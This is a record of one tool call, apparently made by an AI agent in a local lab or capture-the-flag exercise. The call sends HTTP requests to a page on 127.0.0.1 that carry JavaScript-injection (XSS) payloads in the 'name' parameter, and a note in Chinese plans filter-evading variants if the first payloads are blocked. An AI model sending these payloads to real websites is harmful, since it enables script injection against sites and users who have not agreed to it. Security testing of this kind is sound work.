# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 基线与fromCharCode payload回显存活; 若被拦截则改用concat或反引号变体","directly_call_identifier":"js_string_closure_payload_batch","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32881","concurrent":1,"delay-seconds":0,"https":"no","max-body-size":8192,"method":"GET","paths":"|-\n    /page?name=%22%3Balert(1)%3B%2F%2F\n    /page?name=%22%3Balert(String.fromCharCode(88%2C83%2C83))%3B%2F%2F\n    /page?name=qxssmarkxssq%22%3Balert(1)%3B%2F%2F\n","redirect-times":3,"timeout":10}}
```

